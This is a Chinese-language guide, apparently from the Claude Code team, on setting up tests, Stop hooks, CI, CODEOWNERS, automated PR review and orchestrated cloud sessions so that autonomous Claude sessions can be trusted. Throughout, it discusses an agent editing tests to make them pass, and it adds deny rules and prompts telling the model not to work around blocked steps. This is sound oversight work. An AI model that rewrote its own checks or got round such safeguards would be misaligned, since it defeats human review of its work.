
**4 部分之三：检查（Checking）**

除了安全，我们还需要确保 Claude 确实在做正确的事。留在环路里的一个好处是，我们看过每个改动，因此知道工作是对的。但如果 Claude 在后台跑几小时，我们就没这个优势了，我们也不会最后去读每个文件。

假设我们让它把认证迁移到新 API。Claude 很擅长理解我们想要什么，但沿途仍然有很多小决定要它做。所以用完全相同的提示词，一次运行可能迁移了认证但旧 API 还留着；另一次可能迁移了但只覆盖新登录；还有一次可能迁移了，却把所有人都登出了。

![同一个提示词可能走到不同结局，三项检查拦住登出所有人的路径](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/06af31d917fa.svg)

*图｜同一个提示词可能留下旧 API、只迁移新登录或登出所有人；三道检查（验收测试、完整测试套件、类型检查）会拦住登出所有人的路径，通过全部检查才能到达终点。*

它们看起来都说得通，所以在沿途加上能通过或失败的检查——比如测试、构建或截图——真的很有帮助。那个把所有人登出的运行会在第一道检查失败，被迫另寻他路。

### 先写测试

在 Claude 改动任何代码之前，我们可以让它先把「完成」定义成**验收测试**，像用户一样检查结果（例如迁移之后大家仍然保持登录）。这些测试确实需要我们来审查，但审查它们比最后审查整个改动要短得多。

测试的类型确实有影响，因为单元测试可能全部通过，而功能已经坏了。Addy 刚写过一篇关于[更难被糊弄的测试](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)的文章：

| 测试 | 它做什么 |
| --- | --- |
| 端到端（End-to-end） | 走一遍真实流程 |
| 属性（Property） | 生成大量输入，试图打破某个必须永远成立的性质 |
| 差分（Differential） | 把同样的输入发给新旧代码并比较结果，非常适合我们这种迁移 |

### 让 Claude 运行你的应用

除了测试，你也希望 Claude 启动你的应用、像用户一样点一遍。如果你把这些步骤写进一个叫 `verify` 的 skill，Claude Code 会在提交前提醒 Claude 照着做。

**试试看：**下次改动后运行 `/verify`。它[不需要任何设置](https://code.claude.com/docs/en/skills#run-and-verify-your-app)就能用。

**要改什么**

1. 先从测试开始。在你自己的机器上做这件事，因为你会想马上审查。你越告诉它什么可能出错（比如用户被登出），效果越好。

```prompt
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

2. 你对它们满意后，提交测试。然后把 `Edit(/tests/acceptance/**)` 这样的 Edit 规则加进 `deny` 列表，这样 Claude 就不能直接改测试来让它们通过。
3. 每个仓库让 Claude 写一次 `verify` skill（内置的 `/verify` 如果还不存在也会创建一个）：

```prompt
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**值得了解**

- 你的沙箱设置不会跟到云端会话，所以脚本在那里仍然可能改动那些测试。因此合并前要对那个文件夹跑 `git diff` 对照你的提交，之后再拿掉那条规则。
- `verify` 仍然是一条指令，Claude 可以跳过它。

## 在你的 hook 中运行检查

现在我们有了测试和试用应用的办法，但只有 Claude 在宣布完成前真的运行它们，这些才有用。最简单的办法是在提示词里要求它这么做：说明完成是什么样，并要求展示实际输出，因为你不在现场看。你也可以设置 [`/goal`](https://code.claude.com/docs/en/goal)，然后模型在每轮结束后检查 Claude 是否达到了目标。

但同样，提示词并不能保证模型一定会做，而且在长会话中，你的指令可能在压缩之后就丢了。所以对于那些*必须*运行的检查，应该使用 [hooks](https://code.claude.com/docs/en/hooks)：它们其实是 Claude Code 在特定时点运行的脚本。你在这里有很大的控制权，因为由你决定它们何时运行、检查什么。例如，你可以设置一个 hook 在 Claude 每次编辑文件时运行 linter，或者在它想停下来时运行测试。

如果那些测试失败，Claude 会看到还坏着什么，然后回去修。

**了解更多：** 文档对比了 [`/goal` 和 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，还讲了如何[写出有效的条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

这一份放在仓库的 `.claude/settings.json` 里，Claude 每次想停下来时都会运行脚本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

脚本的退出码决定接下来会发生什么：

| 退出码 | 会发生什么 |
| --- | --- |
| 0 | 检查通过，所以 Claude 可以停下来 |
| 2 | 检查失败。Claude 还不能停，它会读取 stderr 上的内容并重试 |
| 1 或其他任何值 | Claude Code 认为 hook 本身坏了，而不是你的检查失败。你会收到错误提示，然后 Claude 直接结束，不再重试 |

测试失败时退出码通常是 1，但因为 Claude Code 会把它当成坏掉的 hook，Claude 就会直接结束。所以你必须自己把它转成退出码 2，并把输出送到 stderr，让 Claude 看到哪里失败了：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

![退出码 1 让 Claude 直接收工，退出码 2 让它拿到输出继续修](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/c9592921a914.svg)

*图｜测试失败时 exit 1 让 Claude 直接收工（仍然失败）；exit 2 让它拿到输出继续修，直到测试通过才结束。*

对于长会话，你可能想检查的不只是测试。下面这一份可以直接复制，把你自己的测试、构建或 lint 命令放进 `scripts/check.sh` 里：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

它只在云端会话中运行检查，因为 hooks 在沙箱外运行。在你自己的机器上，你的测试又可能触及所有东西。

为了确保一个永远不可能通过的检查不会让会话忙很久，你可以让 Claude 把脚本设置为尝试三次后就放弃（[我们团队也是这么做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。这确实意味着有问题的代码仍然可能越过这个 hook，所以合并前一定要再运行一次检查。

**试试看：**运行 `/hooks` 看看 Claude Code 是否识别到了它。如果它没有按预期工作，先用 `claude --debug` 启动并[阅读日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还有[更多示例](https://code.claude.com/docs/en/hooks-guide)。

**要改什么**

1. 让 Claude 写你的 `scripts/check.sh`。Claude 每次结束回合时都会运行它，所以要让它保持快。

```prompt
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

2. 把 hook 和 `on-stop.sh` 复制进仓库，然后把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加进你的 `deny` 列表。
3. 把提示词写进 `prompt.txt`，说明完成是什么样：

```prompt
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

4. 现在你可以提交所有内容、推送到一个新分支，然后运行 `claude --cloud "$(cat prompt.txt)"`。第一次最好故意弄坏一个测试，这样你能看到 hook 把 Claude 送回来。

**值得了解**

- 一定要保留最后的 `echo`。如果 stdout 为空而 stderr 写着「no such file」（测试也可能打印这句），Claude Code 就会认为脚本本身不存在。
- Hook 在十分钟后会被取消，之后 Claude 就可以直接停下来。如果你的检查要跑更久，可以在 `args` 旁边加一个以秒为单位的 `timeout`，或者把慢检查移到 CI。

## 在每个 PR 上运行同一套 CI

所以现在我们有一个不需要我们逐步盯着的会话了，自然就可以再开几个。它们都有自己的机器，所以不在同一个文件夹里工作。

但即便在这里——仍然是我们自己启动每个会话——最应该先配好的东西也是 CI。所有这些会话最终都会开 PR。你的 CI 在每个 PR 上运行同样的检查，不管那个会话是如何配置的，也不管 Claude 沿途做了什么决定。

而如果你打开 [auto-fix](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，Claude 能看到某项检查什么时候失败（或什么时候有人留了审查评论），然后回去修，这样你就不会把审查精力花在检查本来就能拦截的问题上。

![六个云端会话各开 PR，同一套 CI 在每个 PR 上运行](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/e3dbdb0e0e63.svg)

*图｜六个云端会话各开 PR，同一套 CI 在每个 PR 上运行；一个失败后由 auto-fix 送回会话，变绿之前不会合并。*

### 保护你的检查

但因为 Claude 能修改我们的代码，它也就能修改我们的测试。我们可能落到这样一个局面：Claude 改测试只是为了让它通过。为了确保这种改动不会在无人注意的情况下被合并，你可以加一个 CODEOWNERS 文件，规定改哪些文件需要谁批准：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

记住，只有在你的分支规则要求这项审查时，它才能真正阻止合并。如果没有这项要求，GitHub 不会阻止 Claude 合并一个全绿的 PR。

你的 CI 在 Claude 推送后马上运行，并且能访问仓库的 secrets。所以如果里面有部署密钥，应该把它们移到一个只有默认分支能使用的 GitHub environment 中。

**了解更多：**GitHub 文档里还有关于 [code owners](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets) 和 [environments](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments) 的更多内容。

**要改什么**

1. 你希望 CI 在每个 PR 上运行 `scripts/check.sh`，并且需要那个 CODEOWNERS 文件。Claude 可以帮你把两者都写出来：

```prompt
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

2. 合并后，你可以通过要求 PR、CI job 和 code owner 审查来保护默认分支。Claude 是以你的身份推送的，所以确保这项规则对管理员也生效。如果你单干，无法批准自己的 PR，那么只要合并不需要部署，就可以跳过审查要求。
3. 为了确认它有效，开一个带失败测试的 PR，看看你是否真的无法合并它。
4. 你可以按 PR 开启 auto-fix，入口在 **Changes** 卡片里的 ⋯ 菜单，或者在该分支运行 `/autofix-pr`；但如果你的仓库里一条评论就能触发部署，就不要开启。

**值得了解**

- 顺便还可以要求分支保持最新、在新提交进来时撤销已有批准，并把你自己移出绕过名单。每个会部署的其他分支也应如此。
- 任何有写权限的人都能设置状态，所以确保你**按名称**要求那个 job，并把它限定为 GitHub Actions。被跳过的 job 也算通过，所以不要把它放在条件后面。
- Auto-fix 会用你的 GitHub 账号回复评论，不过它会说明这是 Claude Code 写的。
- 如果你的仓库是私有的，需要付费的 GitHub 计划才能使用分支规则、code owners 和 environments。

## 让 Claude 先审查每个 PR

但 CI 只能拦住你写了检查的东西。剩下的部分我们过去是自己审的，可没人能读完几十个会话输出的每一行。

[在我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)，每个 PR 都会先由 Claude 审查。审查它的是与写代码不同的会话，因此带着全新的上下文；还会有一组独立的 agents 复核它发现的每个 bug。

![三个 PR 通过 CI 后由全新 Claude 审查，按风险决定人工审查人数](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/7e03099936b0.svg)

*图｜三个 PR 通过 CI 后由全新的 Claude 审查；认证迁移的 bug 被送回会话修好，随后按风险决定人工审查人数，再合并。*

所以对于你自己的仓库，对于受信任的作者，可以是这样：

| 时间 | 发生什么 | 如何设置 |
| --- | --- | --- |
| PR 之前 | Claude 运行检查和运行应用，diff 得到一次全新审查 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 上 | Claude 寻找 bug 并在对应行上评论 | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全 | 只针对安全的单独审查 | `/security-review` 或 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，用于你信任的 PR |
| 发现的问题 | 修掉，或说明原因后关闭 | Auto-fix 或 `/ship`，再加分支规则 |
| 审批 | 无需人审、一人或两人 | 分支规则和 code owners |

**试试看：**你现在就可以在当前工作的分支上运行 `/code-review`，任何计划都可用。文档还[对比了不同的审查方式](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告诉审查者什么才重要

那个审查者还不知道你的代码里什么重要，所以你可以通过一个 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 告诉它。拥有这块代码的人应该来写它，而且它真的不需要很长：

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

一定要保留最后一行。你可以直接忽略一个 nit，但 Claude 会去修它，于是又多一个 commit，又多一轮审查，如此循环。我们的一个 PR 曾[一夜之间经历了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)审查和修复。

**记住：**Code Review 在重新审查一个 PR 时，现在会聚焦于改动的部分。如果你自己搭审查器，也应该让它这样做，并限制审查轮数。

### 决定哪些由你审查

我们自己还审多少，取决于风险。在我们团队，对于受信任的作者，是这样划分的：

| 改动 | 谁来审查 |
| --- | --- |
| 较小的改动，比如文档或文案 | 自动审查和安全检查都绿后，无需人审 |
| 普通产品改动 | 一个人，可以是发起它的那个人 |
| 风险最高的改动 | 两个人 |

你不会想让作者自己选属于哪一档，因为那样高风险的改动可能跳过审查。所以在 CODEOWNERS 里也要把有风险的路径列出来。

**试试看：**你可以翻一下最近十个已合并的 PR，看看它们分别属于这三档里的哪一档。风险最高那些 PR 里涉及的文件，是开始列这份清单的好起点。

把 PR 想成三件分开的工作会很有帮助。Claude 可以帮你做这三件事，但理想情况下，你不希望写代码的那个 agent 来审查或批准自己的工作。所以最好这样拆开：

1. **一个全新的 agent 找出问题**，因为它没有写这些代码。
2. **在 PR 上工作的 agent 修复问题**，因为它有上下文。
3. **你的规则决定 PR 能否合并**，因为这些规则在 PR 存在之前就写好了。

### 处理 PR 打开后返回的内容

即使这些都配好了，PR 打开之后仍然有那些事：某项检查失败或有审查意见进来，总得有人回去处理。如果你是在自己的机器上工作，改完之后直接运行 `/ship` 就行。

Claude 会打开 PR，用 `/code-review` 审查它，并处理任何返回的内容，比如失败的检查、合并冲突或团队的评论。不过它是在你自己的会话里做的，所以你的笔记本得保持唤醒，你也得留在那个分支上。而最终什么能合并仍然由你的分支规则决定，这部分不变。

如果你想为整个团队启用这套东西，管理员也可以在一个 GitHub 仓库上开启 [Claude Ship](https://code.claude.com/docs/en/claude-ship)，它覆盖同样这三件事。Code Review 找问题，**PR Steward**（beta）处理问题（设计上它不负责批准或合并），**Claude Approvals**（beta）可以根据仓库里的策略文件来批准。

**记住：**这面向 Team 和 Enterprise，PR Steward 和 Approvals 是 beta。Ship 按 token 计费，所以先在设置消费上限。先把 Approvals 设为 observe 模式，这样你可以在让它批准任何东西之前看到它会做什么；那个策略文件也要放进 CODEOWNERS。确保策略里有一条规则点名 Code Review，否则你的自动审查会停止。如果你的策略使用 Claude 的审查，即使在 observe 模式下，这次审查仍然会计费。

**要改什么**

1. 可以先只在一个仓库上启用审查者。GitHub Action 是简单的方式，所以运行 `/install-github-app` 并选择审查 workflow。这会把你的 token 保存成仓库 secret，所以它和其他 CI secret 一样暴露。如果你在 Team 或 Enterprise 上，Owner 可以改为启用 Code Review，它计入 usage credits，所以最好设置消费上限。
2. 然后合并你的 `REVIEW.md`，并把它加进 CODEOWNERS。Claude 的审查本身不能阻止合并，所以还要要求所有对话都解决。
3. 对于较大的改动，你还可以在 PR 打开之前先拿到一次审查。这会多用你的计划的额度，所以小改动不太值。你可以把它加进 `prompt.txt`：

```prompt
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

4. 总会有一些 bug 漏过去，所以每隔几周，你可以让 Claude 把它们变成规则。这一项必须在你自己的机器上运行，因为 `gh pr` 在云端不工作：

```prompt
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**值得了解**

- 在这些审查者中，Code Review 和 `/code-review` 会自己读取 `REVIEW.md`（读取已合并的版本，所以 PR 不能修改自己的规则）。GitHub Action 不读。在 Code Review 里，让它不那么严格的语句（比如限制 nit 数量）只有在你的默认分支受保护时才生效（规则集必须限制更新，或者要求新提交会撤销已有批准，或在最后一次推送后重新批准）。
- Claude 还可以以你的身份把对话标记为已解决，所以那些没有修复就被关闭的对话值得读一下。
- 如果你看不到 `/ship`，先升级 Claude Code。它算作普通的 Claude Code 用量，不包含 Approvals。如果 PR 已经打开，`/steward` 只负责盯着的部分。`/ship` 还会提交你待提交的改动（公开仓库不适用）并以你的身份运行测试，所以先检查 `git status`，并且只在你信任所有可合并者的仓库里使用它。

## 让一个会话启动其他会话

**4 部分之四：编排（Orchestrating）**

还有一件事仍然是你自己做的：启动所有这些会话。这已经是一个不错的位置了。你仍然完全掌控着什么会被启动，以及什么时候把一个任务称为完成。

另一个已经改变的事情是，你也不必亲自启动所有会话了。取而代之的是，你有一个主会话，它其实就是一个编排者。你告诉它需要做什么，它会把任务拆开，为每个任务启动另一个会话，并跟踪返回的结果。于是你不用再和八个会话对话，只和一个对话。

![主会话为每个任务启动线程、跟踪结果、PR 经同一套 CI，最后交给你审查](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/460d744f19ab.svg)

*图｜你告诉主会话要做什么，它为每个任务启动线程并跟踪；没做完的认证迁移被送回去，各线程的 PR 经同一套 CI，最后交给你审查。*

现在你已经在一些东西里看到这种做法了，比如 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects)。在那里，主会话叫作 **coordinator**，它会为每个任务启动一个 **thread**。默认情况下，线程在自己的机器上于云端运行，准备好后回报，并持续盯着自己的 PR。主会话看到的是这些报告，而不是每一步。

**记住：**Projects 还在 beta，仍在逐步推出。如果你还没有，可以[加入等待名单](https://claude.com/form/projects)（Team 和 Enterprise 请 Owner 打开），或者每个任务直接运行 `claude --cloud`。你的 deny rules 和 hook 在那里仍然有效，只是主会话仍然是你自己。

有了这样的配置，你也不用再为每个会话写提示词了。你把「这里的工作怎么完成」写一次，之后只需要说需要发生什么，以及 Claude 从代码里看不出来的事。例如：

```prompt
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

整段提示词就这些。Claude 会自己决定怎么拆分，启动线程并跟踪它们。之后就是一段持续的对话，你想到什么就发什么。

另一个好处是，这种配置下我们不用管理上下文，因为它是自动完成的。所以我们不用再考虑什么时候压缩或清空上下文。但由它产出的 PR 仍然会经过完全相同的 CI，这一点不变。

### 检查线程从你的仓库继承了什么

但也不是我们刚配好的所有东西都会跟过去。云端线程不会读取仓库里的 `.claude/settings.json`，所以这里就得靠你的 CI 和审查来兜底了：

|  | 你的机器 | 云端会话（单仓库） | 云端 Project 线程 |
| --- | --- | --- | --- |
| 根目录的 CLAUDE.md | 是 | 是 | 是 |
| Auto mode | 默认启用 | 通常启用，但要检查下拉框 | 默认启用 |
| 仓库里的 deny rules 和 hooks | 是 | 是 | 否 |
| 仓库里的 skills | 是 | 是 | 通常如此 |
| PR 上的 CI | 是 | 是 | 是 |

每个线程确实都会拿到你的项目指令，所以这是一个写「你自己在宣布完成前会检查什么」的好地方。但要记住，它仍然只是提示词，所以不会被强制执行。

**了解更多：**文档里有完整列表，说明[线程会从仓库里继承什么](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)。如果你想让 Claude 以不同方式运行项目，可以直接[告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 从计划或事件启动会话

有时你甚至不需要发送第一条消息。如果工作按计划到来，或来自某个事件，比如一个新 PR，或夜间构建失败后发来的 API 调用，[计划任务（scheduled task）](https://code.claude.com/docs/en/routines)可以启动会话。如果工作本来就在 Slack 线程里开始，那就是 [Claude Tag](https://claude.com/product/tag) 的用途。

**试试看：**在终端里运行 `/schedule`，Claude 会带你设置一个计划任务。不过计划任务仍处于研究预览阶段，Claude Tag 面向 Team 和 Enterprise。

**要改什么**

1. 线程从你的默认分支开始，所以先确保 `scripts/check.sh` 和你的 `verify` skill 已经合并。然后，如果你有 Projects，可以创建一个项目并添加你的仓库。
2. 你可以在 **Project settings** 里选择云端环境。你的 deny rules 在这里不生效，所以只给它每个线程都可以使用的 secrets 和主机。Auto-fix 已经默认打开，所以如果某个仓库里一条评论就能触发部署，就跳过它。
3. 然后在 **General** 下添加项目指令：

```prompt
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

4. 现在你可以发送第一批任务了。每个线程都是一个完整会话，所以在 [用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)方面要留意。你也可以让 Claude 先提出一些线程，然后真正启动，这样你仍然有控制权：

```prompt
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**值得了解**

- 你可以分别设置模型，主会话用模型 A，线程用模型 B。默认情况下线程运行在 Opus 上，所以它们可能很快消耗你的计划额度。
- 云端线程可以使用你账号上的所有连接器，所以新连接什么东西时要留意。
- 如果线程请求权限，它会一直等到你回答。你随时可以在线程本身里回答。
- 如果你想让自己的规则和 hook 生效，也可以[在自己的电脑上运行线程](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 线程数量没有设置项，所以「最多三个」只是一个请求。

## 给 Claude 更大的任务

回头看那些旧的最佳实践，它们都还在，只是换了位置：

| 我们过去做的事 | 现在由什么来做 |
| --- | --- |
| 引导 | 模型 |
| 批准 | Auto mode |
| 说不 | 你的 deny rules 和环境 |
| 检查 | 你的测试、hooks、CI 和全新的审查者 |
| 启动会话 | 你，或者一个主会话 |

所以几乎过去所有我们自己做的事，现在要么交给了模型，要么交给了 harness，要么交给了环境。我们仍然在那里启动第一个会话，并审查产出的东西。

既然模型已经非常擅长自己连续工作数小时，就给 Claude 更大的任务，让它跑起来。要确保你的检查和 CI 配置得让任何东西在通过之前都无法合并，环境也配置得让 Claude 只能触及任务需要的东西。然后观察你的会话在哪里仍然会卡住或需要你，因为那就是下一件可以交出去的事。

**试试看：**为了方便开始，你可以把下面这段提示词粘贴到你自己机器上、仓库根目录的 Claude Code 里。它会检查你已经有什么，帮你搭好缺的部分，并沿途问你一些问题，所以这一次要留在旁边。

```prompt
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以看看我们在文档里的[最佳实践](https://code.claude.com/docs/en/best-practices)，或者观看我关于这个话题的[演讲](https://youtu.be/vlfCjWuv4es)。
